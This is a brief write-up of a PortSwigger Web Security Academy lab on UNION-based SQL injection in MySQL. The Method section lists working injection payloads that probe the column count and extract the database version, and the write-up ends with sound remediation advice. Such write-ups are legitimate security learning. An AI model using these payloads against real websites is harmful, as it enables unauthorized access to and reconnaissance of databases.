# Lab 07 - SQL Injection: Querying Database Type and Version (MySQL)

**Platform:** PortSwigger Web Security Academy
**Vulnerability:** SQL Injection - UNION-based
**Goal:** Retrieve database version string

## Vulnerability
Parameter: GET /filter?category=
The category value was concatenated directly into a SQL query.

## Method
1. Tested with single quote `'` - got 500 error = injection point confirmed
2. Found column count with:
   Gifts'+UNION+SELECT+NULL,NULL--+
   Page loaded with no error = 2 columns
3. Retrieved version with:
   Gifts'+UNION+SELECT+NULL,@@version--+
   Response returned MySQL version string.

## What I Learned
- On mobile browser, `#` is treated as a fragment and never sent to server. Must use `--+` to comment out rest of query.
- `+` must be used for spaces in URL.

## Impact
Version disclosure lets attacker search for version-specific CVEs and choose correct SQL dialect / exploit.

## Fix
1. Use parameterized queries / prepared statements - never build SQL from user input
2. Return generic error: "Something went wrong" - log real error server-side only
3. Least privilege - web DB user should only SELECT on products
